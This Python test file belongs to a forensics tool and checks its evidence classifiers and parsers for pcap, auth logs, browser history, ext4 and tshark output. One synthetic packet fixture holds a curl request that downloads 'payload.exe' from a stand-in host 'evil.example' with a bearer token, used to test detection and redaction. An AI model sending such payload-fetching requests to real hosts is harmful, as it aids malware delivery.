"""UNIT, literal inputs: signature classification and the offline parsers. Inputs are synthetic and built here from known values."""
import socket
import struct
import sys
import unittest
from pathlib import Path

sys.path[:0] = [str(Path(__file__).resolve().parents[2] / "packages" / "core")]
from argus_core.engine.classify import classify_head  # noqa: E402
from argus_core.engine.parsers import authlog as AL, pcap as PC  # noqa: E402


def udp_dns(name):
    q = b"".join(bytes([len(x)]) + x.encode() for x in name.split(".")) + b"\0" + struct.pack(">HH", 1, 1)
    d = struct.pack(">HHHHHH", 1, 0x100, 1, 0, 0, 0) + q
    u = struct.pack(">HHHH", 4000, 53, 8 + len(d), 0) + d
    ip = struct.pack(">BBHHHBBH4s4s", 0x45, 0, 20 + len(u), 1, 0, 64, 17, 0, socket.inet_aton("10.0.0.2"), socket.inet_aton("10.0.0.1"))
    return b"\0" * 12 + b"\x08\x00" + ip + u


def pcap_of(pkts, magic=0xA1B2C3D4, frac=1e6):
    o = struct.pack("<IHHiIII", magic, 2, 4, 0, 0, 65535, 1)
    for ts, p in pkts:
        o += struct.pack("<IIII", int(ts), int(round((ts % 1) * frac)), len(p), len(p)) + p
    return o


class Classify(unittest.TestCase):
    def t(self, head, size=None):
        return classify_head(head, size if size is not None else len(head))["evidence_type"]

    def test_signatures(self):
        pad = b"\0" * 100
        self.assertEqual(self.t(b"\xd4\xc3\xb2\xa1" + pad), "pcap")
        self.assertEqual(self.t(b"\x0a\x0d\x0d\x0a\x1c\0\0\0\x4d\x3c\x2b\x1a" + pad), "pcap")
        self.assertEqual(self.t(b"ElfFile\0" + pad), "evtx")
        self.assertEqual(self.t(b"regf" + pad), "registry_hive")
        self.assertEqual(self.t(b"SQLite format 3\0" + pad), "sqlite_db")
        self.assertEqual(self.t(b"PK\x03\x04" + pad), "archive")
        self.assertEqual(self.t(b"\x7fELF" + pad), "executable")
        pe = bytearray(b"MZ" + b"\0" * 126)
        pe[60:64] = (64).to_bytes(4, "little")
        pe[64:68] = b"PE\0\0"
        self.assertEqual(self.t(bytes(pe)), "executable")
        self.assertEqual(self.t(b"MZ" + b"\0" * 126), "unknown")                    # MZ alone is not a PE
        self.assertEqual(self.t(b"\x89PNG\r\n\x1a\n" + pad), "image")

    def test_auth_log_needs_content_not_a_name_and_binary_is_unknown(self):
        log = b"2025-11-28T10:00:01+00:00 h sshd[1]: Failed password for x from 1.2.3.4 port 1 ssh2\nNov 28 10:00:02 h sudo: a : USER=root ; COMMAND=/bin/ls\n"
        self.assertEqual(self.t(log), "linux_auth_log")
        self.assertEqual(self.t(b"hello world\n" * 50), "unknown")
        self.assertEqual(self.t(b"\x00" + log), "unknown")
        self.assertEqual(self.t(log[:80]), "unknown")                                  # a single line is not enough

    def test_pdf_and_empty_are_unchanged(self):
        self.assertEqual(self.t(b"%PDF-1.4\n"), "pdf")
        self.assertEqual(self.t(b""), "unknown")


class Pcap(unittest.TestCase):
    def test_dns_and_time_span(self):
        r = PC.parse(pcap_of([(100.25, udp_dns("a.example.org")), (105, udp_dns("b.example.org"))]))
        self.assertEqual((r["packets"], r["first_ts"], r["last_ts"], r["errors"]), (2, 100.25, 105.0, []))
        self.assertEqual([d["qname"] for d in r["dns"]], ["a.example.org", "b.example.org"])

    def test_nanosecond_magic(self):
        r = PC.parse(pcap_of([(7.5, udp_dns("x.org"))], magic=0xA1B23C4D, frac=1e9))
        self.assertEqual((r["ts_resolution"], r["first_ts"]), ("nanosecond", 7.5))

    def test_truncated_record_is_reported_not_guessed(self):
        d = pcap_of([(1, udp_dns("x.org")), (2, udp_dns("y.org"))])[:-10]
        r = PC.parse(d)
        self.assertEqual(r["packets"], 1)
        self.assertTrue(r["errors"])

    def test_non_pcap_and_garbage_are_rejected(self):
        for bad in (b"", b"hello", b"\xd4\xc3\xb2\xa1"):
            with self.assertRaises(ValueError):
                PC.parse(bad)

    def test_unsupported_linktype_packets_are_counted_undecoded(self):
        o = struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 147) + struct.pack("<IIII", 1, 0, 4, 4) + b"abcd"
        r = PC.parse(o)
        self.assertEqual((r["packets"], r["undecoded"], r["flows"]), (1, 1, []))

    def test_pcapng_enhanced_packet(self):
        def blk(t, body):
            n = 12 + len(body)
            return struct.pack("<II", t, n) + body + struct.pack("<I", n)
        shb = blk(0x0A0D0D0A, struct.pack("<IHHq", 0x1A2B3C4D, 1, 0, -1))
        idb = blk(1, struct.pack("<HHI", 1, 0, 0) + struct.pack("<HHBxxx", 9, 1, 9) + struct.pack("<HH", 0, 0))   # if_tsresol = 10^-9
        pk = udns = udp_dns("n.example.org")
        ts = 1_700_000_000 * 10 ** 9
        pad = pk + b"\0" * (-len(pk) % 4)
        epb = blk(6, struct.pack("<IIIII", 0, ts >> 32, ts & 0xFFFFFFFF, len(pk), len(pk)) + pad)
        r = PC.parse(shb + idb + epb)
        self.assertEqual((r["format"], r["packets"], r["first_ts"], r["dns"][0]["qname"]), ("pcapng", 1, 1_700_000_000.0, "n.example.org"))


class AuthLog(unittest.TestCase):
    def test_events_and_time_kinds(self):
        r = AL.parse("2025-01-01T00:00:01+02:00 h sshd[1]: Accepted publickey for u from 10.1.1.1 port 22 ssh2\n"
                     "Jan  1 00:00:02 h sudo:  u : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/id\n"
                     "2025-01-01T00:00:03Z h useradd[2]: new user: name=zed, UID=1\ngarbage\n")
        self.assertEqual([e["kind"] for e in r["events"]], ["ssh_accepted", "sudo", "user_created"])
        self.assertEqual((r["rfc3339_lines"], r["legacy_lines"], r["unmatched_lines"]), (2, 1, 1))
        self.assertEqual(r["events"][1]["ts_kind"], "legacy")

    def test_unrecognised_program_lines_are_not_events(self):
        r = AL.parse("2025-01-01T00:00:01Z h cron[1]: nothing to see\n")
        self.assertEqual((r["events"], r["other_matched_lines"]), ([], 1))


def _chromium_db(path=":memory:"):
    import sqlite3
    c = sqlite3.connect(path)
    c.executescript("create table urls(id integer primary key,url text,title text,visit_count int,last_visit_time int);"
                    "create table visits(id integer primary key,url int,visit_time int);"
                    "create table downloads(id integer primary key,target_path text,tab_url text,start_time int,total_bytes int,danger_type int);"
                    "create table cookies(host_key text, name text, value text); insert into cookies values('x.com','sid','SECRETCOOKIE');")
    def w(sec):
        return int((sec + 11644473600) * 1e6)
    c.execute("insert into urls values(1,'https://example.org/a/b?token=SECRETTOKEN#frag','Example',1,0)")
    c.execute("insert into visits values(1,1,?)", (w(1764324000),))
    c.execute("insert into visits values(2,1,0)")                                           # invalid time (0)
    c.execute("insert into downloads values(1,'/home/u/Downloads/setup.exe','https://dl.example.org/x?k=SECRETKEY',?,100,5)", (w(1764324100),))
    c.commit()
    return c


class Browser(unittest.TestCase):
    def test_chromium_history_times_and_redaction(self):
        from argus_core.engine.parsers import browser as BR
        c = _chromium_db()
        r = BR.parse(c.serialize())
        self.assertEqual(r["flavor"], "chromium")
        self.assertEqual([v["when_utc"] for v in r["visits"]], ["2025-11-28T10:00:00Z", None])        # WebKit epoch converted; 0 is reported invalid, not converted
        self.assertEqual(r["invalid_timestamps"], 2 - 1)
        self.assertEqual(r["visits"][0]["url"], "https://example.org/a/b")
        self.assertTrue(r["visits"][0]["had_query"] and r["visits"][0]["had_fragment"])
        self.assertEqual(r["downloads"][0]["when_utc"], "2025-11-28T10:01:40Z")
        blob = repr(r)
        for secret in ("SECRETTOKEN", "SECRETCOOKIE", "SECRETKEY"):
            self.assertNotIn(secret, blob)

    def test_firefox_prtime(self):
        import sqlite3
        from argus_core.engine.parsers import browser as BR
        c = sqlite3.connect(":memory:")
        c.executescript("create table moz_places(id integer primary key,url text,title text);create table moz_historyvisits(id integer primary key,place_id int,visit_date int);"
                        "insert into moz_places values(1,'https://f.example/x?y=1','F');insert into moz_historyvisits values(1,1,1764324000000000);")
        r = BR.parse(c.serialize())
        self.assertEqual((r["flavor"], r["visits"][0]["when_utc"], r["visits"][0]["url"]), ("firefox", "2025-11-28T10:00:00Z", "https://f.example/x"))

    def test_other_sqlite_is_unknown_and_non_sqlite_rejected(self):
        import sqlite3
        from argus_core.engine.parsers import browser as BR
        c = sqlite3.connect(":memory:")
        c.execute("create table t(a)")
        self.assertEqual(BR.parse(c.serialize())["flavor"], "unknown")
        with self.assertRaises(ValueError):
            BR.parse(b"not sqlite at all")
        with self.assertRaises(ValueError):
            BR.parse(b"SQLite format 3\x00" + b"\xff" * 200)


import shutil  # noqa: E402
import subprocess  # noqa: E402
import tempfile  # noqa: E402


@unittest.skipUnless(shutil.which("mke2fs") and shutil.which("dumpe2fs"), "mke2fs/dumpe2fs not installed: NOT run")
class ExtFs(unittest.TestCase):
    """REAL: a real ext4 image made by mke2fs; the parser's values are compared with what the real dumpe2fs prints for the SAME image."""
    def setUp(self):
        self.d = tempfile.mkdtemp()
        self.img = Path(self.d) / "fs.img"
        subprocess.run(["mke2fs", "-q", "-F", "-t", "ext4", "-L", "EVIDENCE1", "-U", "11111111-2222-3333-4444-555555555555", str(self.img), "16M"], check=True)

    def tearDown(self):
        shutil.rmtree(self.d, ignore_errors=True)

    @staticmethod
    def _dump_header(img):
        import os
        # Resolve the very same binary as the prerequisite check, including relocatable tool installs.
        env = {"LC_ALL": "C", "PATH": "/usr/sbin:/usr/bin:/sbin:/bin"}
        if os.environ.get("LD_LIBRARY_PATH"):
            env["LD_LIBRARY_PATH"] = os.environ["LD_LIBRARY_PATH"]
        return subprocess.run([shutil.which("dumpe2fs"), "-h", str(img)], capture_output=True,
                              text=True, env=env, check=True).stdout

    def test_superblock_matches_dumpe2fs(self):
        from datetime import datetime, timezone
        from argus_core.engine.parsers import extfs as XF
        sb = XF.parse(self.img.read_bytes()[:4096])
        dump = self._dump_header(self.img)
        g = lambda k: next(l.split(":", 1)[1].strip() for l in dump.splitlines() if l.startswith(k + ":"))   # noqa: E731
        self.assertEqual((sb["label"], sb["uuid"]), (g("Filesystem volume name"), g("Filesystem UUID")))
        self.assertEqual((sb["block_size"], sb["blocks"], sb["inodes"]), (int(g("Block size")), int(g("Block count")), int(g("Inode count"))))
        self.assertEqual(sb["fs_type_guess"], "ext4")
        known = set(XF.COMPAT.values()) | set(XF.INCOMPAT.values()) | set(XF.RO_COMPAT.values())
        self.assertEqual(set(sb["features"]), set(g("Filesystem features").split()) & known)        # the real tool's feature list is the ground truth
        self.assertIn("has_journal", sb["features"])
        mk = datetime.strptime(g("Filesystem created"), "%a %b %d %H:%M:%S %Y")           # dumpe2fs prints local time; the process TZ decides the comparison
        local = datetime.fromtimestamp(datetime.fromisoformat(sb["times"]["mkfs"].replace("Z", "+00:00")).timestamp())
        self.assertEqual(local.replace(microsecond=0), mk)

    def test_every_feature_name_and_bit_matches_dumpe2fs(self):
        """Regression: 0x10000/0x20000 were swapped (encrypt/casefold), and 0x2000 (metadata_csum_seed) and RO 0x10 (uninit_bg) used names
        dumpe2fs does not print. Each image sets features explicitly, so the check does not depend on mke2fs defaults."""
        from argus_core.engine.parsers import extfs as XF
        known = set(XF.COMPAT.values()) | set(XF.INCOMPAT.values()) | set(XF.RO_COMPAT.values())
        for opts in ("metadata_csum,metadata_csum_seed", "encrypt", "casefold", "^metadata_csum,uninit_bg"):
            with self.subTest(features=opts):
                img = Path(self.d) / "f.img"
                r = subprocess.run(["mke2fs", "-q", "-F", "-t", "ext4", "-O", opts, str(img), "16M"], capture_output=True, text=True)
                self.assertEqual(r.returncode, 0, r.stderr)
                dump = self._dump_header(img)
                real = next(ln.split(":", 1)[1].split() for ln in dump.splitlines() if ln.startswith("Filesystem features:"))
                parsed = set(XF.parse(img.read_bytes()[:4096])["features"])
                self.assertEqual(parsed, set(real) & known)
                for f in opts.split(","):
                    if not f.startswith("^"):
                        self.assertIn(f, parsed)

    def test_non_ext_data_is_rejected(self):
        from argus_core.engine.parsers import extfs as XF
        with self.assertRaises(ValueError):
            XF.parse(b"\0" * 4096)
        with self.assertRaises(ValueError):
            XF.parse(b"\0" * 100)


def pcap_eth(proto, src, dst, l4):
    ip = struct.pack(">BBHHHBBH4s4s", 0x45, 0, 20 + len(l4), 1, 0, 64, proto, 0, socket.inet_aton(src), socket.inet_aton(dst))
    return b"\0" * 12 + b"\x08\x00" + ip + l4


class PcapRicher(unittest.TestCase):
    """FIXTURE: synthetic packets built here (ground truth chosen in the test)."""

    def _pkts(self):
        def tcp(src, dst, sport, dport, flags, payload=b""):
            return pcap_eth(6, src, dst, struct.pack(">HHIIBBHHH", sport, dport, 0, 0, 0x50, flags, 1000, 0, 0) + payload)
        hello = bytearray()
        sni = b"cdn.bad.example"
        ext = struct.pack(">HH", 0, len(sni) + 5) + struct.pack(">HBH", len(sni) + 3, 0, len(sni)) + sni
        body = b"\x03\x03" + b"\x00" * 32 + b"\x00" + struct.pack(">H", 2) + b"\x13\x01" + b"\x01\x00" + struct.pack(">H", len(ext)) + ext
        hs = b"\x01" + len(body).to_bytes(3, "big") + body
        hello = b"\x16\x03\x01" + struct.pack(">H", len(hs)) + hs
        pk = [(1.0, tcp("10.0.0.9", "10.0.0.1", 40000, 80, 0x18, b"GET /dl/payload.exe?token=SECRET HTTP/1.1\r\nHost: evil.example\r\nUser-Agent: curl/8\r\nAuthorization: Bearer SECRET\r\n\r\n")),
              (2.0, tcp("10.0.0.9", "10.0.0.1", 40001, 443, 0x18, hello))]
        pk += [(3.0 + i * 0.01, tcp("198.51.100.4", "10.0.0.1", 50000, 1000 + i, 0x02)) for i in range(25)]
        pk += [(5.0, tcp("198.51.100.4", "10.0.0.1", 50000, 80, 0x12))]                      # SYN+ACK is not a scan probe
        return pk

    def test_http_tls_and_scan_ground_truth_and_secret_handling(self):
        d = PC.parse(pcap_of(self._pkts()))
        self.assertEqual([(h["method"], h["host"], h["path"], h["user_agent"], h["had_query"]) for h in d["http"]], [("GET", "evil.example", "/dl/payload.exe", "curl/8", True)])
        self.assertNotIn("SECRET", str(d))                                                    # query string dropped, Authorization never read
        self.assertEqual([(t["sni"], t["version"]) for t in d["tls"]], [("cdn.bad.example", "TLS1.2")])
        self.assertEqual([(s["src"], s["dst"], s["distinct_ports"]) for s in d["syn_scan"]], [("198.51.100.4", "10.0.0.1", 25)])


class TsharkFields(unittest.TestCase):
    """FIXTURE: tshark `-T fields` text written by hand in the documented column order. This tests OUR normaliser only; tshark itself is not executed here."""

    def test_parse_ground_truth(self):
        from argus_core.engine.parsers import tshark_fields as TF
        rows = ["1\t1700000000.5\teth:ethertype:ip:udp:dns\t10.0.0.2\t10.0.0.1\t\t\tevil.example\t\t",
                "2\t1700000001.0\teth:ethertype:ip:tcp:http\t10.0.0.2\t93.184.216.34\t\t\t\tevil.example\t",
                "3\t1700000002.0\teth:ethertype:ip:tcp:tls\t10.0.0.2\t93.184.216.34\t\t\t\t\tcdn.bad.example",
                "4\tNOT_A_NUMBER\teth:ethertype:ip:tcp\t10.0.0.2\t93.184.216.34\t\t\t\t\t", "garbage line with too few columns"]
        d = TF.parse("\n".join(rows) + "\n")
        self.assertEqual((d["packets"], d["malformed_rows"], d["first_ts"], d["last_ts"]), (4, 2, 1700000000.5, 1700000002.0))
        self.assertEqual(d["talkers"][0], {"src": "10.0.0.2", "dst": "93.184.216.34", "packets": 3})
        self.assertEqual((d["dns_names"], d["http_hosts"], d["tls_sni"]), ({"evil.example": 1}, {"evil.example": 1}, {"cdn.bad.example": 1}))
        self.assertEqual(d["protocol_chains"]["eth:ethertype:ip:tcp:tls"], 1)

    def test_packet_references_are_numeric_and_smb_is_a_protocol_token(self):
        from argus_core.engine.parsers import tshark_fields as TF
        def line(number, chain, dns=""):
            return "\t".join([number, "1", chain, "", "", "", "", dns, "", ""])
        d = TF.parse("\n".join([line("9", "eth:ip:tcp:smb2"), line("12", "tcp:smb2"),
                                line("13", "tcp:notsmb"), line("2 || tcp", "udp:dns", "invalid"),
                                line("20", "udp:dns", "demo.example")]))
        self.assertEqual(d["smb_protocols"], {"smb2": 2})
        self.assertEqual(d["first_frames"], {"smb_protocols": {"smb2": 9}, "dns_names": {"demo.example": 20}})

    def test_agent_emits_a_frame_locator_and_filter(self):
        from unittest.mock import Mock
        from argus_core.engine.netanalysis import TsharkAgent
        from argus_core.engine.parsers import tshark_fields as TF
        ctx = Mock(inputs={"evidence_id": "synthetic"})
        d = TF.parse("\t".join(["42", "1", "eth:ip:tcp:smb2", "", "", "", "", "", "", ""]))
        ctx.tools.invoke.return_value.output = {"dissection": d, "evidence_sha256": "a" * 64,
                                                "input_truncated": False, "tshark_version": "fixture", "isolation": {}}
        result = TsharkAgent(Mock()).run(ctx)
        obs = result.items[-1]
        self.assertEqual(obs.kind, "observation")
        self.assertEqual(obs.basis[0].locator, "frame 42")
        self.assertEqual(obs.data["display_filter"], "frame.number == 42")

    def test_argv_is_fixed_and_contains_no_caller_input(self):
        from argus_core.engine import netanalysis as NA
        a = NA.argv("/x/tshark", "/tmp/d/capture.bin")
        self.assertEqual(a[:3], ["/x/tshark", "-r", "/tmp/d/capture.bin"])
        self.assertEqual(a.count("-e"), len(NA.TF.FIELDS))
        self.assertIn("-n", a)

    def test_tool_is_unavailable_without_the_binary_and_never_claims_otherwise(self):
        import os
        from argus_core.engine import netanalysis as NA
        old = os.environ.get("PATH")
        os.environ["PATH"] = "/nonexistent"
        os.environ.pop("ARGUS_TSHARK_PATH", None)
        try:
            self.assertIsNone(NA.tshark_version())
        finally:
            os.environ["PATH"] = old
